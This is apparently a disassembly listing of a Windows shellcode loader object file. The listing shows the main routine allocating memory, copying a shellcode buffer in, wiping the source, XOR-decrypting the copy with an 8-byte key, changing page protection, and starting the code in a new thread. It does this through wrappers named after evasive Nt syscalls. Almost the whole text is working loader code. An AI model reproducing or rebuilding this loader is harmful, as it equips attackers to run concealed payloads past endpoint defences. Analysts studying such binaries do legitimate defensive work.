     2bc: 8d 45 b8                     	leal	-0x48(%ebp), %eax
     2bf: c7 44 24 10 00 30 00 00      	movl	$0x3000, 0x10(%esp)     # imm = 0x3000
     2c7: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     2cf: 89 44 24 04                  	movl	%eax, 0x4(%esp)
     2d3: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     2da: e8 00 00 00 00               	calll	0x2df <_main+0x2df>
			000002db:  IMAGE_REL_I386_REL32	_WarCallNtAllocateVirtualMemory
     2df: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     2e2: 85 c0                        	testl	%eax, %eax
     2e4: 0f 84 26 01 00 00            	je	0x410 <_main+0x410>
     2ea: 8b 15 00 00 00 00            	movl	0x0, %edx
			000002ec:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     2f0: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
			000002f4:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     2f8: 89 04 24                     	movl	%eax, (%esp)
     2fb: 89 54 24 08                  	movl	%edx, 0x8(%esp)
     2ff: e8 00 00 00 00               	calll	0x304 <_main+0x304>
			00000300:  IMAGE_REL_I386_REL32	.text$task_memcpy
     304: a1 00 00 00 00               	movl	0x0, %eax
			00000305:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     309: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     311: c7 04 24 00 00 00 00         	movl	$0x0, (%esp)
			00000314:  IMAGE_REL_I386_DIR32	_SHELLCODE_BUFFER
     318: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     31c: e8 00 00 00 00               	calll	0x321 <_main+0x321>
			0000031d:  IMAGE_REL_I386_REL32	.text$task_memset
     321: 31 c0                        	xorl	%eax, %eax
     323: 31 d2                        	xorl	%edx, %edx
     325: 39 15 00 00 00 00            	cmpl	%edx, 0x0
			00000327:  IMAGE_REL_I386_DIR32	_SHELLCODE_SIZE
     32b: 7e 1a                        	jle	0x347 <_main+0x347>
     32d: 8b 5d b8                     	movl	-0x48(%ebp), %ebx
     330: 8a 88 00 00 00 00            	movb	(%eax), %cl
			00000332:  IMAGE_REL_I386_DIR32	_KEY_BUFFER
     336: 01 d3                        	addl	%edx, %ebx
     338: 30 0b                        	xorb	%cl, (%ebx)
     33a: 83 f8 07                     	cmpl	$0x7, %eax
     33d: 74 03                        	je	0x342 <_main+0x342>
     33f: 40                           	incl	%eax
     340: eb 02                        	jmp	0x344 <_main+0x344>
     342: 31 c0                        	xorl	%eax, %eax
     344: 42                           	incl	%edx
     345: eb de                        	jmp	0x325 <_main+0x325>
     347: 8b 45 90                     	movl	-0x70(%ebp), %eax
     34a: c7 44 24 0c 20 00 00 00      	movl	$0x20, 0xc(%esp)
     352: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     359: 89 44 24 18                  	movl	%eax, 0x18(%esp)
     35d: 0f b7 45 9a                  	movzwl	-0x66(%ebp), %eax
     361: 89 44 24 14                  	movl	%eax, 0x14(%esp)
     365: 8d 45 b4                     	leal	-0x4c(%ebp), %eax
     368: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     36c: 8d 45 bc                     	leal	-0x44(%ebp), %eax
     36f: 89 44 24 08                  	movl	%eax, 0x8(%esp)
     373: 8d 45 b8                     	leal	-0x48(%ebp), %eax
     376: 89 44 24 04                  	movl	%eax, 0x4(%esp)
     37a: e8 00 00 00 00               	calll	0x37f <_main+0x37f>
			0000037b:  IMAGE_REL_I386_REL32	_WarCallNtProtectVirtualMemory
     37f: 0f b7 45 94                  	movzwl	-0x6c(%ebp), %eax
     383: 89 74 24 30                  	movl	%esi, 0x30(%esp)
     387: c7 44 24 28 00 00 00 00      	movl	$0x0, 0x28(%esp)
     38f: 89 44 24 2c                  	movl	%eax, 0x2c(%esp)
     393: 8b 45 b8                     	movl	-0x48(%ebp), %eax
     396: c7 44 24 24 00 00 02 00      	movl	$0x20000, 0x24(%esp)    # imm = 0x20000
     39e: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     3a2: 8d 45 c0                     	leal	-0x40(%ebp), %eax
     3a5: c7 44 24 20 00 00 02 00      	movl	$0x20000, 0x20(%esp)    # imm = 0x20000
     3ad: c7 44 24 1c 00 00 00 00      	movl	$0x0, 0x1c(%esp)
     3b5: c7 44 24 18 00 00 00 00      	movl	$0x0, 0x18(%esp)
     3bd: c7 44 24 14 00 00 00 00      	movl	$0x0, 0x14(%esp)
     3c5: c7 44 24 0c ff ff ff ff      	movl	$0xffffffff, 0xc(%esp)  # imm = 0xFFFFFFFF
     3cd: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     3d5: c7 44 24 04 ff 03 1f 00      	movl	$0x1f03ff, 0x4(%esp)    # imm = 0x1F03FF
     3dd: 89 04 24                     	movl	%eax, (%esp)
     3e0: e8 00 00 00 00               	calll	0x3e5 <_main+0x3e5>
			000003e1:  IMAGE_REL_I386_REL32	_WarCallNtCreateThreadEx
     3e5: 8b 45 8c                     	movl	-0x74(%ebp), %eax
     3e8: c7 44 24 08 00 00 00 00      	movl	$0x0, 0x8(%esp)
     3f0: c7 44 24 04 00 00 00 00      	movl	$0x0, 0x4(%esp)
     3f8: 89 44 24 10                  	movl	%eax, 0x10(%esp)
     3fc: 0f b7 45 96                  	movzwl	-0x6a(%ebp), %eax
     400: c7 04 24 ff ff ff ff         	movl	$0xffffffff, (%esp)     # imm = 0xFFFFFFFF
     407: 89 44 24 0c                  	movl	%eax, 0xc(%esp)
     40b: e8 00 00 00 00               	calll	0x410 <_main+0x410>
			0000040c:  IMAGE_REL_I386_REL32	_WarCallNtWaitForSingleObject
     410: 8d 65 f0                     	leal	-0x10(%ebp), %esp
     413: 59                           	popl	%ecx
     414: 5b                           	popl	%ebx
     415: 5e                           	popl	%esi
     416: 5f                           	popl	%edi
     417: 5d                           	popl	%ebp
     418: 8d 61 fc                     	leal	-0x4(%ecx), %esp
     41b: c3                           	retl

Disassembly of section .text$DllMain:

00000000 <_DllMain@12>:
       0: b8 01 00 00 00               	movl	$0x1, %eax
       5: c2 0c 00                     	retl	$0xc
